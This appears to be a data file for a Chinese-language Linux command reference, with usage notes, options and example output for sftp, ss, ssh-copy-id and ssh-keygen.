sftp> rename report.pdf backups/report-old.pdf
sftp> ls backups
report-old.pdf
sftp> rm backups/old.tmp
sftp> rmdir empty_dir
```

rename 的第一个参数是原路径，第二个是新路径，既可以改名也可以跨目录移动。rm 默认只能删文件，删非空目录需要先把里面的文件清掉；操作删除前务必确认路径，远程侧没有回收站。

**用批处理文件自动完成传输**

把一串命令写进文件，用 -b 让 sftp 自动执行，配合密钥认证即可无人值守。

```bash
cat > batch.txt <<\u0027EOF\u0027
lcd /home/bob/Downloads
cd /var/log
mget *.log
bye
EOF
sftp -b batch.txt -i ~/.ssh/id_ed25519 alice@192.168.1.10
```

输出（节选）：

```
sftp> lcd /home/bob/Downloads
sftp> cd /var/log
sftp> mget *.log
Fetching /var/log/access.log to access.log
```

批处理模式下命令会回显，便于日志追踪；若某条关键命令失败，sftp 会立即中止并返回非零状态。想抑制某条命令失败带来的中止，可在该命令前加 -；想抑制回显可加 @。

**调整缓冲区和并发请求数优化高延迟链路**

用 -B 调大缓冲区、-R 调大并发请求数，可以在跨地域的高延迟链路上提升吞吐。

```bash
sftp -B 65536 -R 128 alice@example.com
```

-B 的单位是字节，默认 32768；-R 默认 64。两者增大都会增加内存占用，应按链路情况逐步调整，而不是盲目设到很大。这两个选项也可以通过 -X 的子选项 buffer 和 nrequests 来设置。

**在慢速链路上启用压缩**

用 -C 压缩传输数据，对未压缩的文本、日志效果明显。

```bash
sftp -C alice@192.168.1.10
```

进入会话后用 get 或 put 传输，进度条里的速率会比不压缩时更高；但传输 .zip、.jpg 等已经压缩过的文件时提升很小，还会额外消耗 CPU。

**静默模式与详细调试**

-q 关闭进度和提示，适合脚本；-v 打印详细过程，适合排查问题。

```bash
sftp -q -b batch.txt alice@192.168.1.10
sftp -v alice@192.168.1.10
```

第二条命令的输出会包含 debug1: Connecting to ...、debug1: Authentication succeeded 等行，分别对应建立 TCP 连接和认证成功的阶段。认证卡住时重点看这些调试行，能快速定位是网络不通、主机密钥不匹配还是密钥被拒绝。

**强制使用 IPv4 或 IPv6**

主机同时有两类地址时，用 -4 或 -6 明确选择协议族。

```bash
sftp -4 alice@example.com
sftp -6 alice@example.com
```

若 IPv6 路径不通且没有自动回退，显式用 -4 往往能连上；反过来只有 IPv6 地址的环境则需要 -6。

**通过跳板机连接内网主机并用 -o 设置超时**

目标只能经堡垒机访问时，用 -J 指定跳板机，再用 -o 传入连接超时。

```bash
sftp -J jump.example.com -o ConnectTimeout=10 alice@10.0.0.5
```

ConnectTimeout 让连接超时失败快速返回，避免脚本长时间挂起；跳板机需要允许 TCP 转发。多个跳板机可用逗号分隔，例如 -J jump1,jump2。''',
  ),
  LinuxCommand(
    name: 'ss',
    category: CategoryId.network,
    function: '查看系统 socket 统计信息并列出网络连接与监听端口',
    basicUsage: '''```bash
ss [选项] [过滤表达式]
```

ss 是查看本机网络连接的工具。不带任何参数执行时，它会列出那些已经建立、正在通信的连接，每行告诉你本地用了哪个地址和端口、对端是谁、连接处于什么状态。加上选项后，它能切换视角：只看监听端口、只看某类协议、只看某个进程，或者把内部细节全部展开。

它的数据直接来自内核，通过 netlink 接口获取，因此响应非常快，即使机器上有上万个连接也能瞬间列出。输出按列组织，标题行给出各列含义，理解这些列是用好 ss 的关键。最常打交道的几列是：协议类型、连接状态、收发队列、本地地址端口、对端地址端口，以及占用它的进程。

ss 擅长按状态、地址、端口做过滤。你可以在命令末尾直接写过滤条件，比如 `state established` 只看已建立连接，`dport = :443` 只看目标是 443 端口的连接，`src 192.168.1.0/24` 只看来自某个网段的连接。表达式支持 and、or、not 和括号，能组合出相当精确的查询，不必再从海量输出里手工 grep。

显示进程信息通常需要相应权限，查别人的进程要加 sudo。默认 ss 会尝试把端口解析成服务名（如 22 显示为 ssh），生产排障时一般加 -n 保持数字输出，既快又避免 DNS 解析卡住。需要深入排查延迟、丢包、拥塞等问题时，-i 能显示 TCP 的内部指标如 RTT、拥塞窗口、重传情况，这是 ss 很有价值的一面。''',
    options: '''- `-t` / `--tcp`：只显示 TCP socket。想看 HTTP、SSH 这类连接时加上它。

- `-u` / `--udp`：只显示 UDP socket。DNS、DHCP 等无连接协议用它查看。

- `-l` / `--listening`：只显示处于监听状态的 socket，也就是服务端打开等着连接的端口。默认情况下监听 socket 是被省略的。

- `-a` / `--all`：显示所有 socket，包括监听中的和已建立连接的。想看全貌时用它。

- `-p` / `--processes`：显示占用 socket 的进程信息，通常形如 `users:(("sshd",pid=678,fd=3))`，给出进程名、PID 和文件描述符。查看其他用户的进程需要 root 权限。

- `-n` / `--numeric`：不解析服务名和主机名，端口以数字显示（如 22 而非 ssh），带宽显示精确数值。排障时几乎总该加它。

- `-e` / `--extended`：显示扩展信息，格式为 `uid:<uid> ino:<inode> sk:<cookie>`，分别是所属用户 ID、VFS inode 号和 socket 标识，便于追查归属。

- `-m` / `--memory`：显示每个 socket 的内存使用情况，形如 `skmem:(r...,rb...,t...,tb...,...)`，涵盖接收/发送缓冲区、已用内存、丢弃包数等。

- `-i` / `--info`：显示 TCP 内部信息，如 `rtt`（往返时间）、`cwnd`（拥塞窗口）、`rto`（重传超时）、`mss`、`bytes_acked`、`segs_out` 等，是诊断网络性能的重要依据。这也是 ss 相比传统 netstat 的明显优势之一，后者基本看不到这些 TCP 内部细节。

- `-s` / `--summary`：打印总览统计，按协议和状态汇总 socket 数量。它不逐条解析 socket，在连接数极大时特别快。

- `-4` / `--ipv4`：只显示 IPv4 socket，等价于 `-f inet`。

- `-6` / `--ipv6`：只显示 IPv6 socket，等价于 `-f inet6`。

- `-o` / `--options`：显示定时器信息，形如 `timer:(keepalive,12min,0)`，包含定时器类型、还有多久触发、已重传次数，可观察连接处于保活、TIME-WAIT、零窗口探测等状态。

- `-K` / `--kill`：尝试强制关闭显示的 socket，成功关闭的会被列出，内核不支持关闭的会被跳过，仅支持 IPv4 和 IPv6。属于破坏性操作，慎用。

- `-d` / `--dccp`：显示 DCCP（数据报拥塞控制协议）socket，这类连接较少见，通常输出为空。

- `-f <协议族>` / `--family=<协议族>`：显示指定协议族的 socket，支持的族有 `unix`、`inet`、`inet6`、`link`、`netlink`、`vsock`、`tipc`、`xdp`。

- `-H` / `--no-header`：不显示标题行，便于用 awk、cut 等工具做脚本化处理。

- `--fib-lookup`：部分较新版本 iproute2 提供的选项，用于查询内核 FIB（转发信息库）的路由决策，判断访问某个目的地址时流量会从哪个接口、经哪个网关出去，作用类似 `ip route get`。需要注意主流 ss 手册页并未收录此选项，可用性因发行版和版本而异，使用前请先执行 `ss --help` 确认；若系统不支持，请改用 `ip route get <地址>` 达到同样目的。

- 过滤表达式写在命令末尾，常用 `state <状态>` 按状态过滤，以及 `dst`/`src` 按地址、`dport`/`sport` 按端口过滤，多个条件可用 `and`、`or`、`not` 和括号组合，例如 `ss -tn \u0027state established and dport = :443\u0027`。''',
    examples: '''**查看所有 TCP 和 UDP 监听端口及对应进程**

这是最常用的组合，`ss -tulnp` 一眼看清机器上开了哪些服务。下面逐字段解释输出。

```bash
sudo ss -tulnp
```

输出：

```
Netid   State    Recv-Q  Send-Q  Local Address:Port   Peer Address:Port   Process
udp     UNCONN   0       0       0.0.0.0:53            0.0.0.0:*            users:(("dnsmasq",pid=1234,fd=5))
tcp     LISTEN   0       128     0.0.0.0:22            0.0.0.0:*            users:(("sshd",pid=678,fd=3))
tcp     LISTEN   0       128     [::]:22               [::]:*               users:(("sshd",pid=678,fd=4))
tcp     LISTEN   0       511     127.0.0.1:3306        0.0.0.0:*            users:(("mysqld",pid=901,fd=12))
```

逐列解释：`Netid` 是 socket 的协议类型，这里是 tcp 或 udp（若开了 IPv6 会出现 tcp6、udp6）；`State` 是状态，监听的 TCP 显示 LISTEN，未连接的 UDP 显示 UNCONN；`Recv-Q` 是接收队列，表示尚未被应用读取的数据量；`Send-Q` 是发送队列，表示已发出但未确认的数据量，对监听 socket 往往和 backlog 容量相关。

`Local Address:Port` 是本机绑定的地址和端口，`0.0.0.0:22` 表示在所有 IPv4 地址的 22 端口监听，`[::]:22` 是 IPv6 的等价写法，`127.0.0.1:3306` 表示只在本地回环地址监听，外部无法访问；`Peer Address:Port` 是对端地址端口，监听或 UDP 未连接时通常是 `0.0.0.0:*` 或 `[::]:*`。`Process` 由 -p 产生，`users:(("进程名",pid=PID,fd=FD))` 给出占用该 socket 的进程名、PID 和文件描述符。

**按 TCP 状态查看所有连接**

`ss -tan` 列出所有状态的 TCP 连接，不带 -p 所以没有进程列。

```bash
ss -tan
```

输出：

```
State      Recv-Q  Send-Q  Local Address:Port   Peer Address:Port
LISTEN     0       128     0.0.0.0:22           0.0.0.0:*
ESTAB      0       0       192.168.1.10:22      192.168.1.20:45678
ESTAB      0       36      192.168.1.10:44620   151.101.52.249:443
TIME-WAIT  0       0       192.168.1.10:54321   93.184.216.34:80
```

这里各列含义同上，只是 State 更丰富：`LISTEN` 表示服务端在监听；`ESTAB`（established，已建立）表示连接正常通信中，第一行是别人连进来的 SSH，第二行是本机主动访问外部 443；`TIME-WAIT` 是主动关闭连接后的等待状态，用于确保最后的 ACK 可靠送达并让旧报文失效，短暂出现属正常，过多则可能耗尽端口。其他常见状态还有 `SYN-SENT`（已发 SYN 等待回应）、`SYN-RECV`（收到 SYN 等待确认）、`CLOSE-WAIT`（对端已关闭、本地应用还没关）、`FIN-WAIT-1/2`（关闭过程进行中）。

**查看默认输出**

不带选项时，ss 列出已建立的连接。

```bash
ss
```

输出：

```
Netid  State   Recv-Q  Send-Q  Local Address:Port  Peer Address:Port
tcp    ESTAB   0       0       192.168.1.10:51422  151.101.52.249:443
tcp    ESTAB   0       0       192.168.1.10:51424  140.82.114.4:443
```

默认省略监听 socket，只显示像上面这样正在通信的连接。

**只看 TCP 监听端口**

-t 限制协议，-l 限制状态，组合后精确定位监听服务。

```bash
ss -tln
```

输出：

```
State   Recv-Q  Send-Q  Local Address:Port  Peer Address:Port
LISTEN  0       128     0.0.0.0:22          0.0.0.0:*
LISTEN  0       511     127.0.0.1:3306      0.0.0.0:*
```

**只看 UDP socket**

用 -u 查看无连接协议。

```bash
ss -uln
```

输出：

```
State   Recv-Q  Send-Q  Local Address:Port  Peer Address:Port
UNCONN  0       0       0.0.0.0:53          0.0.0.0:*
UNCONN  0       0       127.0.0.53:53       0.0.0.0:*
```

UDP 没有连接状态，未绑定对端时显示 UNCONN。

**按状态过滤已建立的连接**

用 state 表达式精确筛选。

```bash
ss -tn state established
```

输出只包含 ESTAB 行，适合统计当前活跃连接数，例如再接 `wc -l` 计数（记得减去标题行）。

**查看连接对应的进程**

加 -p 把端口和进程对应起来。

```bash
sudo ss -tnp
```

输出行末尾带进程信息：

```
ESTAB  0  0  192.168.1.10:51422  151.101.52.249:443  users:(("curl",pid=2345,fd=3))
```

由此能看出是哪个进程发起了这条连接。查看其他用户的进程需要 sudo。

**保持数字端口输出**

加 -n 避免服务名解析。

```bash
ss -tlnp -n
```

端口显示为 22、3306 等数字，而不是 ssh、mysql，速度更快也更直观。

**查看 socket 的扩展信息**

-e 显示 uid、inode 和 cookie。

```bash
ss -tn -e state established
```

输出行末尾出现：

```
uid:1000 ino:45678 sk:1234 <->
```

uid 是所属用户 ID，ino 是 socket 在内核中的 inode 号，可用于关联进程打开的文件描述符。

**查看 socket 内存使用**

-m 展示缓冲区内存情况。

```bash
ss -tn -m state established
```

输出行后有类似：

```
skmem:(r0,rb131072,t0,tb262144,f0,w0,o0,bl0,d0)
```

分别表示接收已用/接收缓冲上限、发送已用/发送缓冲上限、排队内存、丢弃包数等，内存偏高可能意味着数据处理不及时。

**查看 TCP 内部信息诊断性能问题**

-i 显示往返时间、拥塞窗口等指标，这是排查慢连接的利器。

```bash
ss -ti dst 151.101.52.249
```

输出行后附带：

```
cubic wscale:7,7 rto:204 rtt:12.3/2.1 ato:40 mss:1460 cwnd:10
bytes_acked:5231 bytes_received:8901 segs_out:12 segs_in:15
```

rtt 是平均往返时间及其波动，rto 是重传超时，cwnd 是拥塞窗口，mss 是最大报文段，bytes_acked 和 segs_out 是已确认字节和发出段数。相比 netstat 几乎不提供这类内部数据，ss 的 -i 能直接看到 TCP 的健康状况，这正是它更适合现代网络排障的原因。

**查看 socket 汇总统计**

-s 给出整体概览。

```bash
ss -s
```

输出：

```
Total: 312 (kernel 0)
TCP:   18 (estab 6, closed 4, orphaned 0, synrecv 0, timewait 4/0), ports 0

Transport Total     IP        IPv6
*         0         0         0
RAW       0         0         0
UDP       5         3         2
TCP       14        9         5
```

一眼看出各类 socket 的数量分布，连接数千上万时用它比逐条列出高效得多。

**只显示 IPv4 或 IPv6**

-4 和 -6 分别限定地址族。

```bash
ss -tln -4
ss -tln -6
```

第一条只列 IPv4 监听（地址形如 0.0.0.0:22），第二条只列 IPv6（形如 [::]:22）。

**查看定时器信息**

-o 展示连接处于哪种定时器状态。

```bash
ss -tn -o state time-wait
```

输出末尾带：

```
timer:(timewait,58sec,0)
```

表示处于 TIME-WAIT 定时器、还有 58 秒到期、重传次数为 0。保活连接会显示 keepalive。

**显示 DCCP socket**

-d 用于查看较少见的 DCCP 协议。

```bash
ss -d
```

多数系统没有 DCCP 连接，因此通常什么也不输出，属正常现象。

**按端口表达式过滤**

用 dport、sport 精确筛选端口。

```bash
ss -tn \u0027dport = :443\u0027
ss -tnp \u0027( sport = :22 or dport = :22 )\u0027
```

第一条只看目的端口为 443 的连接，第二条用括号组合，找出所有源或目的端口为 22 的 SSH 相关连接。表达式要用引号包住。

**无表头输出便于脚本处理**

-H 去掉标题行，方便 awk 抽取。

```bash
ss -tlnH | awk \u0027{print \$4}\u0027
```

只打印本地地址端口那一列（第 4 列），得到纯端口列表，适合写进自动化巡检脚本。

**强制关闭指定 socket**

-K 尝试关闭匹配的连接，属于危险操作。

```bash
sudo ss -K dst 192.168.1.100
```

会强制关闭与 192.168.1.100 通信的 socket，对端连接会被重置。仅在你明确知道后果时使用，避免误杀正常业务连接。''',
  ),
  LinuxCommand(
    name: 'ssh-copy-id',
    category: CategoryId.network,
    function: '把本地公钥安装到远程主机实现免密登录',
    basicUsage: '''```bash
ssh-copy-id [-i 公钥文件] [-p 端口] [-o ssh选项] [用户@]主机名
```

ssh-copy-id 做的事情可以用一句话概括：把本机的公钥送到远程主机，追加进那个账户的授权密钥列表。它先在本机查找公钥，默认自动挑选 ~/.ssh 目录下最近修改过的 id*.pub 文件并排除证书公钥，然后用账号密码登录远程主机，把公钥内容接到远程用户家目录下的 .ssh/authorized_keys 文件末尾。如果远程的 .ssh 目录或授权文件不存在，脚本会创建它们并设置合适的权限。整个过程只搬运公钥，私钥始终留在本机，不会上传到任何地方。

要安装指定的公钥，用 -i 给出公钥文件路径。当远程主机的 SSH 服务不在默认端口上，用 -p 指定端口号，脚本会把端口传给内部的登录过程。需要给登录过程附加额外设置时用 -o，比如缩短连接超时、临时放宽主机密钥检查、指定跳转机，这些选项原本是 SSH 客户端认识的写法，这里原样转交。要登录的用户和主机名写在最后，省略用户名时脚本使用本机当前用户名。

脚本在复制之前会先登录一次，检查哪些公钥已经安装过，避免重复写入相同的行。如果确定要无条件写入，可以用 -f 跳过这一步检查。只想知道会发生什么而不真正改动远程文件时，用 -n 预演，它会列出本来要添加的公钥而不执行复制。某些远程主机只允许 sftp 不允许执行命令，这时 -s 让脚本改用 sftp 的方式放置授权文件。较新的版本还可以用 -t 指定远程授权文件的路径，用 -F 指定要使用的 SSH 配置文件。

安装完成后，脚本会打印成功添加了多少把钥匙，并提示你用相应的用户名和主机名登录一次做验证。此时再用密码登录就不再需要，因为远程主机已经认得你的公钥，本地私钥会对登录请求签名，远程用授权文件里的公钥验证签名即可。如果登录时仍然要求密码，先确认用的私钥与刚安装的公钥确实是一对，再确认远程用户的家目录、.ssh 目录和 authorized_keys 文件的权限没有被设置得过于宽松，权限过宽时一些 SSH 服务会直接忽略授权文件。''',
    options: '''- `-i 公钥文件`：指定要安装的公钥文件，省略时脚本会自动挑选家目录下 ~/.ssh 中最近修改过的 id*.pub 文件，并排除证书类型的公钥。用其他类型或自定路径的密钥时必须给出这个选项，脚本会根据公钥路径推断对应的私钥位置。

- `-p 端口`：指定远程主机 SSH 服务的端口，用于服务跑在非默认端口的场景。该端口会被传给内部的登录过程，提示信息里也会带上。

- `-f`：强制模式，跳过检查远程是否已有相同公钥的步骤，直接把公钥写入授权文件。适合明确知道要重装、或者远程账户不允许执行检查命令的情况，但可能产生重复的条目。

- `-n`：预演模式，只列出本来要安装的公钥，不真正修改远程文件。用于在正式安装前确认选中的公钥是否正确。

- `-s`：使用 sftp 方式安装，而不是在远程执行命令。适用于远程账户只允许 sftp 的环境。

- `-o ssh选项`：把一个 SSH 客户端选项原样传给内部的登录过程，可以重复多次。常见的有 ConnectTimeout、StrictHostKeyChecking、ProxyJump 等。

- `-F 配置文件`：指定要使用的 SSH 客户端配置文件，里面可以定义主机别名、端口、用户等设置。

- `-t 目标路径`：指定远程主机上授权密钥文件的路径，省略时为目标用户家目录下的 .ssh/authorized_keys。远程 SSH 服务使用非标准配置时需要它。

- `-h`：打印简短的帮助信息并退出，列出该脚本支持的选项。-? 与它等效。''',
    examples: '''**安装默认公钥到远程主机**

最简单也是最常见的用法，把 ~/.ssh/id_rsa.pub 安装到远程账户，中途会要求输入一次该账户的密码。

```bash
ssh-copy-id user@192.168.1.10
```

输出：

```
/usr/bin/ssh-copy-id: INFO: Source of key(s) to be installed: "/home/user/.ssh/id_rsa.pub"
/usr/bin/ssh-copy-id: INFO: attempting to log in with the new key(s), to filter out any that are already installed
/usr/bin/ssh-copy-id: INFO: 1 key(s) remain to be installed -- if you are prompted now it is to install the new keys
user@192.168.1.10\u0027s password: 

Number of key(s) added: 1

Now try logging into the machine, with:   "ssh \u0027user@192.168.1.10\u0027"
and check to make sure that only the key(s) you wanted were added.
```

开头的三行 INFO 依次说明选取的公钥文件、正在登录检查已有密钥、有多少把钥匙待安装。password 一行是远程主机在索要账户密码，仅此一次。Number of key(s) added: 1 表示成功添加了一把公钥。最后的提示告诉你可以用给出的命令登录验证，并检查授权文件里是否只有你期望的公钥。

**安装指定的公钥文件**

当默认公钥不是想用的那把，或者密钥放在非标准路径时，用 -i 明确指定。

```bash
ssh-copy-id -i ~/.ssh/id_ed25519.pub user@192.168.1.10
```

输出：

```
/usr/bin/ssh-copy-id: INFO: Source of key(s) to be installed: "/home/user/.ssh/id_ed25519.pub"
/usr/bin/ssh-copy-id: INFO: attempting to log in with the new key(s), to filter out any that are already installed
/usr/bin/ssh-copy-id: INFO: 1 key(s) remain to be installed -- if you are prompted now it is to install the new keys
user@192.168.1.10\u0027s password: 

Number of key(s) added: 1

Now try logging into the machine, with:   "ssh -i /home/user/.ssh/id_ed25519 \u0027user@192.168.1.10\u0027"
and check to make sure that only the key(s) you wanted were added.
```

Source of key(s) 一行反映了 -i 指定的路径。最后的登录提示里带上了 -i 和私钥路径，提醒以后验证时要使用这把私钥；若这把私钥放在默认位置，直接登录即可。

**连接到非默认端口的 SSH 服务**

远程 SSH 服务监听在 2222 端口时，用 -p 指定，否则脚本会连默认端口而失败。

```bash
ssh-copy-id -p 2222 user@192.168.1.10
```

输出：

```
/usr/bin/ssh-copy-id: INFO: Source of key(s) to be installed: "/home/user/.ssh/id_rsa.pub"
/usr/bin/ssh-copy-id: INFO: attempting to log in with the new key(s), to filter out any that are already installed
/usr/bin/ssh-copy-id: INFO: 1 key(s) remain to be installed -- if you are prompted now it is to install the new keys
user@192.168.1.10\u0027s password: 

Number of key(s) added: 1

Now try logging into the machine, with:   "ssh -p 2222 \u0027user@192.168.1.10\u0027"
and check to make sure that only the key(s) you wanted were added.
```

最后的提示命令里出现了 -p 2222，说明端口信息被正确传递，以后登录也要带上同样的端口。

**传递额外的 SSH 选项**

用 -o 可以把客户端选项交给登录过程，这里限制连接超时并临时跳过主机密钥确认。

```bash
ssh-copy-id -o ConnectTimeout=10 -o StrictHostKeyChecking=no user@192.168.1.10
```

输出：

```
/usr/bin/ssh-copy-id: INFO: Source of key(s) to be installed: "/home/user/.ssh/id_rsa.pub"
/usr/bin/ssh-copy-id: INFO: attempting to log in with the new key(s), to filter out any that are already installed
/usr/bin/ssh-copy-id: INFO: 1 key(s) remain to be installed -- if you are prompted now it is to install the new keys
user@192.168.1.10\u0027s password: 

Number of key(s) added: 1

Now try logging into the machine, with:   "ssh -o ConnectTimeout=10 -o StrictHostKeyChecking=no \u0027user@192.168.1.10\u0027"
and check to make sure that only the key(s) you wanted were added.
```

-o 可以重复多次，每个后面跟一个选项。StrictHostKeyChecking=no 会跳过主机身份确认，只适合一次性自动化场景，日常使用不建议长期关闭，以免失去对中间人攻击的防护。

**强制安装公钥**

-f 跳过已有的公钥检查，直接追加写入，适合远程账户权限受限、无法执行检查命令的情况。

```bash
ssh-copy-id -f -i ~/.ssh/id_rsa.pub user@192.168.1.10
```

输出：

```
/usr/bin/ssh-copy-id: INFO: Source of key(s) to be installed: "/home/user/.ssh/id_rsa.pub"
user@192.168.1.10\u0027s password: 

Number of key(s) added: 1

Now try logging into the machine, with:   "ssh \u0027user@192.168.1.10\u0027"
and check to make sure that only the key(s) you wanted were added.
```

与常规流程相比，这里少了 attempting to log in 那一行检查信息，说明脚本没有事先比对已有密钥。副作用是远程授权文件里可能出现完全相同的两行，虽然不影响登录，但会让文件变得杂乱。

**预演安装过程**

-n 只展示将要安装的内容，不改动远程主机，适合正式执行前做确认。

```bash
ssh-copy-id -n -i ~/.ssh/id_ed25519.pub user@192.168.1.10
```

输出：

```
/usr/bin/ssh-copy-id: INFO: Source of key(s) to be installed: "/home/user/.ssh/id_ed25519.pub"
/usr/bin/ssh-copy-id: INFO: attempting to log in with the new key(s), to filter out any that are already installed
/usr/bin/ssh-copy-id: INFO: 1 key(s) remain to be installed -- if you are prompted now it is to install the new keys
user@192.168.1.10\u0027s password: 
=-=-=-=-=-=-=-=
Would have added the following key(s):

ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGk9xQ2vB7nLp0WtYzR4sM8cJ1dH6fU3aKq9eZ5nR7 user@host
=-=-=-=-=-=-=-=
```

Would have added the following key(s) 下面列出的就是将被追加的公钥全文，两段等号之间是预演输出的边界。远端文件没有被修改，可以把这里的公钥内容与本地文件核对，确认无误后再去掉 -n 正式执行。

**在只允许 sftp 的主机上安装**

远程账户被限制为只能使用 sftp 时，-s 让脚本改用 sftp 协议放置授权文件。

```bash
ssh-copy-id -s user@192.168.1.10
```

输出：

```
/usr/bin/ssh-copy-id: INFO: Source of key(s) to be installed: "/home/user/.ssh/id_rsa.pub"
/usr/bin/ssh-copy-id: INFO: attempting to log in with the new key(s), to filter out any that are already installed
/usr/bin/ssh-copy-id: INFO: 1 key(s) remain to be installed -- if you are prompted now it is to install the new keys
user@192.168.1.10\u0027s password: 

Number of key(s) added: 1

Now try logging into the machine, with:   "sftp \u0027user@192.168.1.10\u0027"
and check to make sure that only the key(s) you wanted were added.
```

最后的提示命令变成了 sftp 而不是 ssh，反映这次安装走的是 sftp 通道。这种方式不依赖远程执行 shell 命令，适合受限制的账户。

**查看远程已安装的授权密钥**

安装后登录远程主机，查看授权文件确认公钥确实被写进去了。

```bash
ssh user@192.168.1.10 \u0027cat ~/.ssh/authorized_keys\u0027
```

输出：

```
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCcp+nddEpJdG7723/0ruKsytS1ELpBqlpO5RsmfrNVYd1Wnbqk9Z98jBCkfTzfquGvnPvZRLG7CRvPGNrBGw69TQm2KNCMO80Cf3ZajBT7KXUYrJM0Cph3roS2228GEir9sMrYYvErFZlwJLAfMqcXxcFWSm2osNAFReSXKPCdWTSQRXXXx2J/5yJUmr1jhHch0OLleftlnwIOImkEfaoq/4pwBTEboXd3wTEH9QLmlxEJAhhQPDmJAbgmE8hpDgyYoSlAoDYtyIS9SKJ9Y8gZG+qgLzI6/PtXs9I8D7336OIpx7fVytIjcJXjucfQ/Nf31R+U46jYwIsz9pTnHR8x demo@example.com
```

文件里一行就是一把被授权的公钥，字段依次为算法标识、密钥数据和注释。这里的注释 demo@example.com 应当与本地公钥文件末尾一致，若发现多余的公钥，应手动删除对应行以免带来安全隐患。

**验证免密登录**

安装成功后重新登录一次，远程直接返回命令结果而不再询问密码，说明公钥认证生效。

```bash
ssh user@192.168.1.10 \u0027hostname; whoami\u0027
```

输出：

```
web-server-01
user
```

第一行是远程主机名，第二行是登录后的用户名。整个过程中没有出现 password 提示，证明免密登录配置成功。如果仍然提示输入密码，多半是本地使用的私钥与安装的公钥不是一对，或者远程授权文件权限过宽被 SSH 服务忽略。

**为不同用户安装公钥**

把公钥安装到远程的另一个账户，例如管理员账户，只需在目标位置换一个用户名。

```bash
ssh-copy-id -i ~/.ssh/id_rsa.pub admin@192.168.1.10
```

输出：

```
/usr/bin/ssh-copy-id: INFO: Source of key(s) to be installed: "/home/user/.ssh/id_rsa.pub"
/usr/bin/ssh-copy-id: INFO: attempting to log in with the new key(s), to filter out any that are already installed
/usr/bin/ssh-copy-id: INFO: 1 key(s) remain to be installed -- if you are prompted now it is to install the new keys
admin@192.168.1.10\u0027s password: 

Number of key(s) added: 1

Now try logging into the machine, with:   "ssh \u0027admin@192.168.1.10\u0027"
and check to make sure that only the key(s) you wanted were added.
```

公钥被写入的是 admin 用户家目录下的授权文件，因此只对 admin 这个账户生效。用其他账户登录时仍需各自的授权配置，密码提示中的用户名也随之变成了 admin。''',
  ),
  LinuxCommand(
    name: 'ssh-keygen',
    category: CategoryId.network,
    function: '生成查看转换与管理 SSH 密钥对',
    basicUsage: '''```bash
ssh-keygen [-q] [-t 类型] [-b 位数] [-C 注释] [-f 文件] [-N 口令] [其他操作选项]
```

ssh-keygen 用来创建一对数学上相互关联的密钥，一个私钥必须妥善保存在本地，一个公钥可以安全地交给别人。生成时它会在终端上打印点阵进度，然后展示密钥的指纹和一幅由字符组成的随机图，最后把私钥和公钥分别写进两个文件。什么都不带直接运行时，它会依次询问保存位置与私钥口令，默认把 RSA 私钥存到 ~/.ssh/id_rsa，把对应的公钥存到 ~/.ssh/id_rsa.pub。如果 ~/.ssh 目录不存在，它会自动创建，但私钥文件的权限会设为只有自己可读写，公钥则可以被别人读取。

密钥类型通过 -t 指定，常用的是 rsa、ecdsa 和 ed25519。rsa 的兼容性最好，-b 可以指定 2048 或 4096 这样的位数；ecdsa 用椭圆曲线，-b 只能取曲线规定的 256、384、521 等有限值；ed25519 位数固定，不需要也不接受 -b 调整。注释用 -C 指定，它会被加在公钥文件的末尾，通常写成邮箱或用途说明，方便日后辨认这把钥匙属于谁、用在什么地方。想换掉默认的保存位置，用 -f 给出完整路径；想让生成过程不问口令，用 -N 后跟空字符串直接设定空口令，反过来也可以给私钥加一个口令，每次使用私钥时都要输入它，即使私钥文件被拿走也多一层保护。

密钥生成之后，日常操作主要围绕查看与转换展开。-l 读取密钥文件并显示指纹，加上 -v 会同时画出行随机图，方便人工肉眼比对两把钥匙是否一致；-E 可以切换指纹的哈希算法，常见的是默认的 SHA256 和兼容性更好的 MD5。-y 从私钥里推导出对应的公钥，在只有私钥文件时用它重建公钥。-e 把 OpenSSH 格式的公钥导出成 SECSH 格式，-i 则做相反的导入转换，在需要与某些非 OpenSSH 工具交换密钥时很有用。-q 让整个过程保持安静，只在脚本里需要静默生成时使用。

管理已知的远程主机密钥是它的另一项常见用途。每次连接一台新主机会把对方主机密钥记入 ~/.ssh/known_hosts，当远程主机重装系统后密钥发生变化，连接会给出警告，这时 -F 可以按主机名查找记录在哪一行，-R 可以把该主机的旧记录移除，移除之后原文件会被保留为 .old 备份。要修改已有私钥的口令，用 -p 指定私钥文件，再用 -P 给出旧口令、-N 给出新口令，整个过程不涉及重新生成密钥，公钥保持不变。

使用过程中有几个细节值得留意。私钥文件一旦丢失就无法恢复，只能重新生成一把并重新分发公钥；私钥的权限过于宽松会导致一些 SSH 实现拒绝使用它，因此不要把它改成所有人都可读。公钥文件的末尾注释可以自由修改而不影响密钥本身，但中间那段 base64 编码的密钥数据不能有任何改动，哪怕多一个空格也会让指纹改变。指纹是密钥的短小标识，比对指纹是确认两把公钥是否相同的可靠方式，而随机图只是给人看的辅助手段，安全性上以指纹为准。''',
    options: '''- `-t 类型`：指定要生成的密钥类型，可用 rsa、ecdsa、ecdsa-sk、ed25519、ed25519-sk 等。省略时的默认类型取决于 OpenSSH 版本，现代版本默认 ed25519，旧版本默认 rsa。

- `-b 位数`：指定密钥的位数，主要对 rsa 有效，常见取 2048 或 4096，位数越高越难被破解但生成和验证稍慢。对 ed25519 无效，因为它的位数是固定的。

- `-C 注释`：给密钥附加一段说明文字，写在公钥文件末尾。通常用邮箱或主机用途，方便在多把密钥中区分，注释不参与密钥运算，改动它不会影响指纹。

- `-f 文件`：指定密钥的保存路径，生成时会写入该文件以及同名加 .pub 后缀的公钥文件。省略时使用默认的 ~/.ssh/id_类型。

- `-N 口令`：直接设定新私钥的口令，脚本里常跟空字符串表示不设口令。交互式生成时这一项通过提示输入，写成选项可以避免停下来等待。

- `-P 旧口令`：指定已有的旧口令，主要用于 -p 修改口令或 -c 修改注释时验证身份。交互式操作会提示输入，给出该选项就能非交互执行。

- `-p`：修改已有私钥的口令，需要配合 -f 指定私钥文件，并用 -P 和 -N 给出旧口令与新口令。修改口令不会改变密钥本身，公钥保持不变。

- `-F 主机名`：在 known_hosts 文件中查找指定主机的密钥记录，会打印出匹配的主机名、算法和密钥内容以及所在行号。常用来确认某台主机的密钥是否被记录、记录在哪一行。

- `-R 主机名`：从 known_hosts 文件中删除指定主机的所有密钥记录。删除前会显示被移除记录的行号，原文件会被保留为同名的 .old 备份。

- `-l`：显示指定密钥文件的指纹，输出依次包含位数、指纹值、注释和密钥类型，默认使用 SHA256 哈希算法。

